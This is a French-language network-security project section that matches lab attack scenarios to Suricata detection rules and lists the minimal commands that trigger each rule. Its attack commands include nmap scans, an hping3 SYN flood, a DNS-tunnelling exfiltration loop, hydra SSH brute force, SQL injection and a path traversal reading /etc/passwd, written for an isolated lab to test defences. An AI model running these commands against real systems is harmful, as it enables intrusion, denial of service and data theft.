# 8. Une règle de détection par scénario (P4 → P5, P6)

> Interface avec P6 : « P6 fournit les scénarios, P4 fournit une règle de détection par scénario ».
> Règles proposées : [`regles-proposees.rules`](regles-proposees.rules), vérifiées par `python3 suricata/tools/lint_regles.py --table docs/04-ids-ips/regles-proposees.rules`.
> Propriétaire final des règles et des seuils : **P5** (`suricata/rules/p5-local.rules`). Identifiants de scénarios : livrable 1, § 7.2 ; P6 les reprend dans `scenarios/catalogue-scenarios.md`.

## 8.1 Correspondance scénario → règle → résultat attendu

| Scénario | SID (local) | Interface | Action | Sév. | État A attendu | État B attendu | MITRE |
|---|---|---|---|---|---|---|---|
| **N1** client → site 80/443 | — | WAN | — | — | autorisé, aucune alerte | autorisé, inspecté, **aucune alerte** (FP = 0) | — |
| **N2** site → BD 3306 | (1000013 ne doit **pas** se déclencher) | DMZ | — | — | autorisé | autorisé, aucune alerte | — |
| **N3** DNS/NTP employés → pare-feu | (1000018 ne doit pas se déclencher) | Employés | — | — | autorisé | autorisé, aucune alerte | — |
| **N4** admin distant SSH par wg0 | 1000017 si flux **hors** SSH | wg0 | alert | 2 | sans objet | SSH : aucune alerte ; autre flux : alerte | T1133 |
| **N5** PC2 → PC1 | — | (aucune) | — | — | possible, non vu | possible, **non vu** (angle mort assumé) | — |
| **N6** la BD initie une connexion | 1000015 (TCP), 1000016 (UDP hors NTP) | Serveurs | alert | 2 | non vu (LAN) | refusé, **alerte**, pas de quarantaine | T1041 |
| **N7** poste admin SSH → serveurs | — | Admin | — | — | autorisé | autorisé, aucune alerte | — |
| **A1** balayage SYN | 1000001 (20 SYN/5 s hors 80/443) | WAN | **drop** | 1 | seuls 80/443 répondent | **drop** + quarantaine | T1046 |
| **A1** balayages NULL / Xmas | 1000004 / 1000005 | WAN | **drop** | 1 | idem | **drop** au 1er paquet + quarantaine | T1046 |
| **A2** inondation SYN (y c. source usurpée) | 1000002 (500 SYN/s) | WAN | alert | 2 | service dégradé | alerte, **jamais** de quarantaine | T1498 |
| **A3** tunnel DNS depuis PC2 | **1000018** (nouveau, ≥ 10 requêtes à étiquette ≥ 30 car. en 60 s) | Employés | alert | 2 | non détecté (référence A0) | alerte + analyse par l'assistant IA | T1071.004 |
| **A4** PC2 → BD / poste admin | 1000003, 1000011 (1er SYN), 1000010 (3 pings/10 s) | Employés | alert | 1 | accès **réussi, aucune trace** | refusé (pare-feu), alerte au 1er SYN, quarantaine | T1021, T1018 |
| **A5** force brute SSH depuis le WAN | 1000006 (5 SYN/60 s vers 22) | WAN | alert | 1 | bloqué (pare-feu) | bloqué, alerte, quarantaine | T1110 |
| **A6** injection SQL | 1000008 | WAN | **drop** | 1 | non détecté | **drop** + quarantaine | T1190 |
| **A6** traversée de répertoire | 1000009 | WAN | **drop** | 1 | non détecté | **drop** + quarantaine | T1190 |
| **A6** force brute du formulaire | 1000007 (10 POST /login en 60 s) | WAN | alert | 1 | non détecté | alerte + quarantaine | T1110 |
| serveur web compromis | 1000012 (DMZ → interne), 1000013 (DMZ → Serveurs hors 3306), 1000014 (DMZ → extérieur) | DMZ | alert | 2 | — | alerte, notification | T1021, T1059 |
| **F1** panne de Suricata | absence de `stats` > 30 s | — | — | — | — | filtrage maintenu, panne détectée en 30 s | — |
| **F2** SYN flood + navigation | 1000002 | WAN | alert | 2 | latence en hausse | latence mesurée, site disponible | T1498 |
| **F3** arrêt de la réponse auto | (inchangé) | — | — | — | — | les `drop` en ligne restent actifs | — |

« Sév. » = `alert.severity` dans eve.json (`priority` de la règle) ; **1 = éligible à la quarantaine** pour P5.

## 8.2 Paramètres d'attaque minimaux pour déclencher chaque règle (pour P6)

Labo isolé uniquement. Ce sont des valeurs **minimales** ; P6 fixe les paramètres de campagne.

| SID | Commande indicative (depuis…) | Pourquoi ça déclenche |
|---|---|---|
| 1000001 | `nmap -sS -Pn -p 1-100 10.0.10.10` (Attaquant) | > 20 SYN en 5 s vers des ports ≠ 80/443 |
| 1000004 | `nmap -sN -Pn -p 22 10.0.10.10` | segment TCP sans drapeau |
| 1000005 | `nmap -sX -Pn -p 22 10.0.10.10` | FIN+PSH+URG |
| 1000002 | `hping3 -S -p 80 --flood 10.0.10.10` (≥ 500 SYN/s) | seuil par destination |
| 1000018 | `for i in $(seq 12); do dig $(head -c 30 /dev/urandom \| base32 \| tr -d '=' \| tr 'A-Z' 'a-z').exfil.test @10.0.21.1; done` (PC2) | étiquette ≥ 30 caractères, ≥ 10 en 60 s |
| 1000003 | `nc -zv -w1 10.0.22.50 3306` (PC2) | 1 SYN Employés → Serveurs |
| 1000011 | `nc -zv -w1 10.0.23.100 22` (PC2) | 1 SYN Employés → Admin |
| 1000010 | `ping -c 3 -i 0.5 10.0.22.50` (PC2) | 3 echo en 10 s hors pare-feu |
| 1000006 | `hydra -l root -P liste.txt -t 4 ssh://192.168.100.1` (Attaquant) | 5 SYN vers 22 en 60 s |
| 1000007 | 10× `curl -s -d 'u=a&p=b' http://10.0.10.10/login` | 10 POST /login en 60 s |
| 1000008 | `curl "http://10.0.10.10/produits.php?id=1%20UNION%20SELECT%201,2"` | `union … select` dans l'URI normalisée |
| 1000009 | `curl --path-as-is "http://10.0.10.10/../../etc/passwd"` | `../` dans l'URI brute |
| 1000015 | `nc -zv -w1 192.168.100.10 4444` (BD) | la BD initie un SYN |
| 1000017 | `nc -zv -w1 10.0.22.50 3306` (admin distant, dans le tunnel) | flux hors SSH dans wg0 |

## 8.3 Points à valider par P5

1. **SID 1000018 (A3)** : aucun SID ne couvrait A3 dans le tableau 5.2 du livrable 1. P4 propose cette règle ; à intégrer à `p5-local.rules` ou à remplacer par la catégorie `emerging-dns`.
2. **1000001 rev 2** : exclusion de 80/443 ajoutée, conformément au tableau 5.2. Elle évite qu'un client qui ouvre beaucoup de connexions vers le site soit vu comme un scan.
3. **1000006** : destination `any` (et non `$HOME_NET`), parce que l'attaquant vise en pratique l'adresse WAN du pare-feu 192.168.100.1, qui n'appartient pas à `HOME_NET`.
4. **1000007** : le chemin `/login` dépend de l'application installée par P1 sur le serveur web : à aligner.
5. **1000008 / 1000009** : HTTP uniquement. Si le site n'est servi qu'en HTTPS, ces règles ne voient rien. Garder le port 80 ouvert pendant la campagne, ou le documenter en section 9.
6. Seuils définitifs (20/5 s, 500/s, 5/60 s, 10/60 s, 3/10 s) : à confirmer après la phase 1 de P7 (FP = 0 sur N1–N7).
